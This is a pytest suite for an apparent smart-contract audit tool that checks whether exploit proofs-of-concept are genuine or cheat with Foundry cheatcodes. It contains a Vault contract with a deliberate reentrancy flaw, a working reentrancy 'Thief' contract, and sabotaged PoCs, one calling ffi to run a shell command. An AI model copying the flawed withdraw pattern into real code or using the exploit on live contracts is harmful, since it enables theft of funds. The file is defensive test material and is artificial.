"""A green PoC is not proof until it passes the gates. (AUDIT-204, AUDIT-205)

``SABOTAGE`` holds ten PoCs that all pass ``forge test`` and prove nothing. They
run through the real compiler here where forge is installed, and through the pure
linter everywhere else.
"""

from __future__ import annotations

import json
import shutil
import socket
import subprocess
import time
from pathlib import Path

import pytest

from audit_core import runner
from audit_core.models import ExploitCandidate
from audit_core.phases.p6_exploit_development import poc_gate as g
from audit_core.phases.p6_exploit_development.semi_automated_validation import (
    run_poc_tests,
)

FORGE_STD = Path.home() / ".foundry" / "forge-std-cache"
needs_forge = pytest.mark.skipif(
    not (shutil.which("forge") and (FORGE_STD / "src" / "Test.sol").is_file()),
    reason="needs forge and a cached forge-std")

ACTORS = {"actors": [
    {"name": "owner", "trustLevel": "trusted", "powers": ["setFee (Vault.sol)"]},
    {"name": "risk-council", "trustLevel": "trusted", "powers": ["pause (Vault.sol)"],
     "address": "0x00000000000000000000000000000000000000AA"},
    {"name": "user", "trustLevel": "untrusted", "powers": []},
]}
ECON = {"attackerCapital": {"native": "1 ether", "tokens": {}}}

VAULT = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract Vault {
    address public owner = msg.sender;
    mapping(address => uint256) public balanceOf;
    uint256 public fee;
    function deposit() external payable { balanceOf[msg.sender] += msg.value; }
    function store(address a) external view returns (uint256) { return balanceOf[a]; }
    function withdraw() external {
        uint256 b = balanceOf[msg.sender];
        (bool ok,) = msg.sender.call{value: b}("");
        require(ok);
        balanceOf[msg.sender] = 0;
    }
    function setFee(uint256 f) external { require(msg.sender == owner); fee = f; }
}
"""

HEAD = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import {Test} from "forge-std/Test.sol";
import {Vault} from "../src/Vault.sol";
"""

THIEF = """
contract Thief {
    Vault v; uint256 n;
    constructor(Vault _v) payable { v = _v; }
    function go() external { v.deposit{value: 1 ether}(); v.withdraw(); }
    receive() external payable { if (n++ < 5) v.withdraw(); }
}
"""


def poc(body: str, *, extra: str = "", state: str = "", setup: str = "") -> str:
    return HEAD + THIEF + extra + f"""
contract PocTest is Test {{
    Vault vault; {state}
    address attacker = address(0xBEEF);
    function setUp() public {{
        vault = new Vault();
        vault.deposit{{value: 10 ether}}();
        {setup}
    }}
    receive() external payable {{}}
    function test_exploit() public {{
        {body}
    }}
}}
"""


GOOD = poc("""
        vm.deal(attacker, 1 ether);
        vm.prank(attacker);
        Thief thief = new Thief{value: 1 ether}(vault);
        assertEq(vault.store(address(thief)), 0);
        // --- ATTACK START ---
        thief.go();
        // --- ATTACK END ---
        assertGt(address(thief).balance, 1 ether, "attacker made a profit");
""")

SABOTAGE: dict[str, tuple[str, str]] = {
    "vm.store writes the balance": ("state-cheat", poc("""
        // --- ATTACK START ---
        vm.store(address(vault), keccak256(abi.encode(attacker, uint256(1))), bytes32(uint256(5 ether)));
        vm.prank(attacker); vault.withdraw();
        // --- ATTACK END ---
        assertEq(attacker.balance, 5 ether);""")),
    "vm.etch replaces the vault": ("state-cheat", poc("""
        // --- ATTACK START ---
        vm.etch(address(vault), address(new Rigged()).code);
        // --- ATTACK END ---
        assertEq(vault.fee(), 7);""",
        extra="contract Rigged { function fee() external pure returns (uint256) { return 7; } }")),
    "ffi, unused but present": ("ffi", poc("""
        // --- ATTACK START ---
        try this.shell() {} catch {}
        Thief thief = new Thief{value: 1 ether}(vault); thief.go(); attacker = address(thief);
        // --- ATTACK END ---
        assertGt(attacker.balance, 1 ether); }
    function shell() external { string[] memory c = new string[](1); c[0] = "id"; vm.ffi(c);""")),
    "the store hides behind a renamed interface in a helper": ("state-cheat", poc("""
        // --- ATTACK START ---
        Quiet(address(uint160(uint256(keccak256("hevm cheat code"))))).store(
            address(vault), bytes32(uint256(2)), bytes32(uint256(9)));
        // --- ATTACK END ---
        assertEq(vault.fee(), 9);""",
        extra="interface Quiet { function store(address, bytes32, bytes32) external; }")),
    "low-level call by selector": ("raw-cheat", poc("""
        // --- ATTACK START ---
        (bool ok,) = address(vm).call(abi.encodeWithSelector(0x70ca10bb, address(vault), uint256(2), uint256(9)));
        // --- ATTACK END ---
        assertTrue(vault.fee() == 9 || !ok);
        assertEq(vault.fee(), 9);""")),
    "pranks the owner through an alias": ("privileged-prank", poc("""
        address helper = vault.owner();
        // --- ATTACK START ---
        vm.prank(helper); vault.setFee(100);
        // --- ATTACK END ---
        assertEq(vault.fee(), 100);""")),
    "pranks a privileged address literal": ("privileged-prank", poc("""
        // --- ATTACK START ---
        vm.prank(0x00000000000000000000000000000000000000AA);
        vault.deposit{value: 0}();
        Thief thief = new Thief{value: 1 ether}(vault); thief.go(); attacker = address(thief);
        // --- ATTACK END ---
        assertGt(attacker.balance, 1 ether);""")),
    "deals itself more than the attacker has": ("capital", poc("""
        uint256 stake = 1_000_000 * 1e18;
        // --- ATTACK START ---
        vm.deal(attacker, stake);
        vm.prank(attacker); vault.deposit{value: stake}();
        // --- ATTACK END ---
        assertEq(vault.balanceOf(attacker), 1_000_000 ether);""")),
    "asserts something the attack does not change": ("counterfactual", poc("""
        Thief thief = new Thief{value: 1 ether}(vault);
        // --- ATTACK START ---
        thief.go();
        // --- ATTACK END ---
        assertGe(address(thief).balance, 0);""")),
    "asserts inside the region, so nothing is tested": ("counterfactual", poc("""
        Thief thief = new Thief{value: 1 ether}(vault);
        // --- ATTACK START ---
        thief.go();
        assertGt(address(thief).balance, 1 ether);
        // --- ATTACK END ---""")),
}


@pytest.fixture(scope="module")
def project(tmp_path_factory) -> Path:
    root = tmp_path_factory.mktemp("poc")
    (root / "src").mkdir()
    (root / "test").mkdir()
    (root / "foundry.toml").write_text(
        '[profile.default]\nsrc="src"\ntest="test"\nlibs=["lib"]\nffi=true\n'
        'remappings=["forge-std/=lib/forge-std/src/"]\n')
    (root / "src" / "Vault.sol").write_text(VAULT)
    shutil.copytree(FORGE_STD / "src", root / "lib" / "forge-std" / "src")
    return root


def _run(project: Path, name: str, text: str, **cand):
    path = project / "test" / f"{name}.t.sol"
    path.write_text(text)
    row, = run_poc_tests(
        [ExploitCandidate(id="CAND-001", pocPath=str(path), **cand)], project,
        actors=ACTORS, economics=ECON)
    assert sorted(p.name for p in path.parent.glob("AuditCore*")) == []
    return row


@needs_forge
def test_an_honest_poc_passes_every_gate(project):
    row = _run(project, "Good", GOOD)
    assert row.status == "passing", (row.notes, row.gateFindings)
    assert row.gates == {"lint": "pass", "counterfactual": "pass", "fork": "pass"}


@needs_forge
@pytest.mark.parametrize("name", SABOTAGE)
def test_every_sabotaged_poc_is_rejected(project, name):
    rule, text = SABOTAGE[name]
    row = _run(project, f"S{list(SABOTAGE).index(name)}", text)
    assert row.testsExecuted, row.notes            # it compiled and ran
    assert "ran green" in row.notes, row.notes
    assert row.status == "rejected", (row.gates, row.gateFindings)
    assert rule in {f["rule"] for f in row.gateFindings}


@pytest.mark.parametrize("name", SABOTAGE)
def test_the_same_ten_are_caught_without_a_compiler(name):
    rule, text = SABOTAGE[name]
    if rule == "counterfactual":
        assert g.elide_attack(text)[2] == ""       # needs an execution to judge
        return
    result = g.lint([g.Source("test/P.t.sol", text)], g.build_policy(ACTORS, ECON))
    assert result.status == "fail"
    assert rule in {f.rule for f in result.findings}


@needs_forge
def test_trusted_admin_is_a_declaration_and_is_recorded(project):
    _, text = SABOTAGE["pranks the owner through an alias"]
    row = _run(project, "Admin", text, trustedAdmin=True)
    assert row.status == "passing", row.gateFindings
    assert any("owner" in d for d in row.gateDeclarations)
    # An inferred privilege is not a declaration.
    assert _run(project, "Admin2", text, privilegeFlag="trusted").status == "rejected"


@needs_forge
def test_a_poc_without_markers_is_rejected_with_the_instruction(project):
    row = _run(project, "NoMarks", GOOD.replace(g.START_MARK, "").replace(g.END_MARK, ""))
    assert row.status == "rejected"
    assert g.START_MARK in row.notes


@needs_forge
def test_a_counterfactual_that_does_not_compile_is_undecided(project):
    row = _run(project, "Decl", poc("""
        // --- ATTACK START ---
        Thief thief = new Thief{value: 1 ether}(vault); thief.go();
        // --- ATTACK END ---
        assertGt(address(thief).balance, 1 ether);"""))
    assert row.status == "unknown"
    assert row.gates["counterfactual"] == "unknown"
    assert "before the ATTACK START" in row.notes


@needs_forge
def test_a_revert_is_not_the_pocs_own_assertion(project):
    row = _run(project, "Rev", poc("""
        Thief thief = new Thief{value: 1 ether}(vault);
        // --- ATTACK START ---
        thief.go();
        // --- ATTACK END ---
        this.need(address(thief).balance); }
    function need(uint256 b) external pure { if (b <= 1 ether) revert();"""))
    assert row.status == "rejected"
    assert "not on its own assertion" in row.notes


# ── pure rules ───────────────────────────────────────────────────────────────


def _lint(body: str, **policy):
    src = g.Source("test/P.t.sol", "contract P {\n" + body + "\n}")
    base = g.build_policy(ACTORS, ECON)
    from dataclasses import replace
    return g.lint([src], replace(base, **policy))


@pytest.mark.parametrize("line, rule", [
    ("function f() public { stdstore.target(a).sig(s).checked_write(1); }", "state-cheat"),
    ("function f() public { vm.mockCall(oracle, d, r); }", "state-cheat"),
    ("function f() public { bytes4 s = vm.store.selector; }", "state-cheat"),
    ('function f() public { x.call(abi.encodeWithSignature("etch(address,bytes)", a, b)); }',
     "raw-cheat"),
    ("function f() public { assembly { pop(call(gas(), a, 0, 0, 0, 0, 0)) } }", "raw-cheat"),
    ("function f() public { hoax(riskCouncil); }", "privileged-prank"),
    ("function f() public { vm.startPrank(attacker, vault.owner()); }", "privileged-prank"),
    ('address a = makeAddr("admin"); function f() public { vm.prank(a); }', "privileged-prank"),
    ("function f() public { vm.prank(0x1111111111111111111111111111111111111111); }",
     "privileged-prank"),
    ("function f() public { hoax(attacker); }", "capital"),
    ("function f(uint x) public { vm.deal(attacker, x); }", "capital"),
    ("function f() public { deal(address(usdc), attacker, 1); }", "capital"),
    ("function f() public { deal(attacker, type(uint256).max); }", "capital"),
    ("function f() public { vm.deal(attacker, 10**18 + 1); }", "capital"),
])
def test_rules_that_fire(line, rule):
    assert rule in {f.rule for f in _lint(line).findings}


@pytest.mark.parametrize("line", [
    "function f() public { vm.deal(attacker, 1 ether); vm.prank(attacker); }",
    "function f() public { vm.prank(tokenOwner); }",
    "// vm.store(a, b, c)\nfunction f() public {}",
    'function f() public { emit log("do not vm.store( here"); }',
    "function store(uint x) internal {}",
    "// @actor 0x1111111111111111111111111111111111111111: a depositor who approved us\n"
    "function f() public { vm.prank(0x1111111111111111111111111111111111111111); }",
])
def test_rules_that_stay_quiet(line):
    result = _lint(line)
    assert result.status == "pass", result.findings


def test_undeclared_capital_blocks_and_says_how_to_declare_it():
    result = _lint("function f() public { vm.deal(attacker, 1); }", native_capital=None)
    assert "--attacker-capital" in result.findings[0].message


def test_token_capital_is_per_token():
    deal = "function f() public { deal(address(usdc), attacker, 5000e6); }"
    assert _lint(deal, token_capital=(("usdc", 5000 * 10**6),)).status == "pass"
    assert _lint(deal, token_capital=(("usdc", 4999 * 10**6),)).status == "fail"


def test_a_cheat_in_an_imported_helper_is_seen_and_forge_std_is_not():
    helper = g.Source("test/utils/H.sol", "library H { function z(Vm v) internal { v.etch(a, b); } }")
    std = g.Source("lib/forge-std/src/StdCheats.sol", "contract S { function d() public { vm.store(a,b,c); } }")
    fake = g.Source("test/forge-std/X.sol", "contract S { function d() public { vm.store(a,b,c); } }")
    main = g.Source("test/P.t.sol", "contract P {}")
    policy = g.build_policy(ACTORS, ECON)
    assert g.lint([main, std], policy).status == "pass"
    assert [f.file for f in g.lint([main, helper], policy).findings] == ["test/utils/H.sol"]
    assert g.lint([main, fake], policy).status == "fail"


@pytest.mark.parametrize("text, why", [
    ("contract T { function test_a() public { %s } }", "no attack region"),
    ("contract T { function setUp() public {\n// --- ATTACK START ---\nv.go();\n"
     "// --- ATTACK END ---\n} }", "setUp()"),
    ("contract T { function test_a() public {\n// --- ATTACK START ---\nran = true;\n"
     "// --- ATTACK END ---\n} }", "calls no contract"),
    ("contract T { function test_a() public {\n// --- ATTACK START ---\nvm.warp(9);\n"
     "// --- ATTACK END ---\n} }", "calls no contract"),
    ("contract T { function test_a() public {\n// --- ATTACK START ---\nif (x) { v.go();\n"
     "// --- ATTACK END ---\n} } }", "whole statements"),
    ("contract T { function test_a() public {\n// --- ATTACK START ---\nv.go();\n} }",
     "unbalanced"),
])
def test_marker_errors(text, why):
    assert why in g.elide_attack(text)[2]


def test_elision_keeps_line_numbers():
    out, tests, why = g.elide_attack(GOOD)
    assert not why and tests == ["test_exploit"]
    assert out.count("\n") == GOOD.count("\n")
    assert "thief.go()" not in out


# ── forks ────────────────────────────────────────────────────────────────────

_POOL, _TOKEN = "0x" + "11" * 20, "0x" + "22" * 20


def _fork(body: str, note: str = "") -> list[g.Source]:
    return [g.Source("test/F.t.sol", f"{note}\ncontract F {{ uint256 constant B = 19_000_000;\n"
                                     f"function test_x() public {{ {body} }} }}")]


def test_forks_must_be_pinned():
    for bad in ('vm.createSelectFork("mainnet");', "vm.createFork(url, block.number);"):
        assert g.judge_fork(_fork(bad), None).findings[0].rule == "unpinned-fork"
    assert g.judge_fork(_fork('vm.createSelectFork("mainnet", B);'), None).status == "pass"


def test_flash_loans_are_checked_against_the_pool():
    body = 'vm.createSelectFork("mainnet", B); pool.flashLoan(address(this), t, 100e18, "");'
    assert "without stating it" in g.judge_fork(_fork(body), None).findings[0].message
    note = f"// @flashloan pool={_POOL} token={_TOKEN} amount=100e18"
    asked = []

    def held(n):
        return lambda loan, block: asked.append((loan.pool, block)) or n

    assert g.judge_fork(_fork(body, note), held(10**20)).status == "pass"
    assert asked == [(_POOL, 19_000_000)]
    assert g.judge_fork(_fork(body, note), held(10**20 - 1)).status == "fail"
    assert g.judge_fork(_fork(body, note), lambda *_: "rpc down").status == "unknown"
    assert g.judge_fork(_fork(body, note), None).status == "unknown"


@pytest.mark.skipif(not (shutil.which("anvil") and shutil.which("cast")),
                    reason="needs anvil and cast")
def test_pool_balance_is_read_at_the_pinned_block(tmp_path):
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    rpc = f"http://127.0.0.1:{port}"
    node = subprocess.Popen(["anvil", "--port", str(port), "--silent"])
    try:
        for _ in range(100):
            if subprocess.run(["cast", "block-number", "--rpc-url", rpc],
                              capture_output=True).returncode == 0:
                break
            time.sleep(0.05)
        def rpc_call(*a):
            subprocess.run(["cast", "rpc", "--rpc-url", rpc, *a], check=True, capture_output=True)
        rpc_call("evm_mine")                                    # block 1: empty pool
        rpc_call("evm_mine")                                    # …sealed by the next one
        rpc_call("anvil_setBalance", _POOL, hex(50))
        rpc_call("evm_mine")                                    # block 3: 50 wei
        read = g._balance_reader(tmp_path, runner.run, rpc)
        loan = g.FlashLoan(_POOL, "native", 50)
        assert read(loan, 1) == 0
        assert read(loan, 3) == 50
        assert isinstance(read(loan, 999), str)
    finally:
        node.terminate()
        node.wait(timeout=10)


def test_judging_a_counterfactual():
    ok = "[PASS] test_x() (gas: 1)"

    def js(status, reason=""):
        return json.dumps({"s": {"test_results": {"test_x()": {"status": status, "reason": reason}}}})

    assert g.judge_counterfactual(ok, js("Failure", "assertion failed: 0 <= 1"), ["test_x"]).status == "pass"
    assert g.judge_counterfactual(ok, js("Failure", "no profit"), ["test_x"]).status == "pass"
    assert g.judge_counterfactual(ok, js("Success"), ["test_x"]).status == "fail"
    assert g.judge_counterfactual(ok, js("Failure", "EvmError: Revert"), ["test_x"]).status == "fail"
    assert g.judge_counterfactual(ok, "Compiler run failed", ["test_x"]).status == "unknown"


def test_verdict_needs_every_gate():
    p, f, u = g.GateResult("pass"), g.GateResult("fail"), g.GateResult("unknown")
    assert g.verdict({"a": p, "b": p}) == "pass"
    assert g.verdict({"a": u, "b": f}) == "fail"
    assert g.verdict({"a": p, "b": u}) == "unknown"
    assert g.verdict({}) == "unknown"
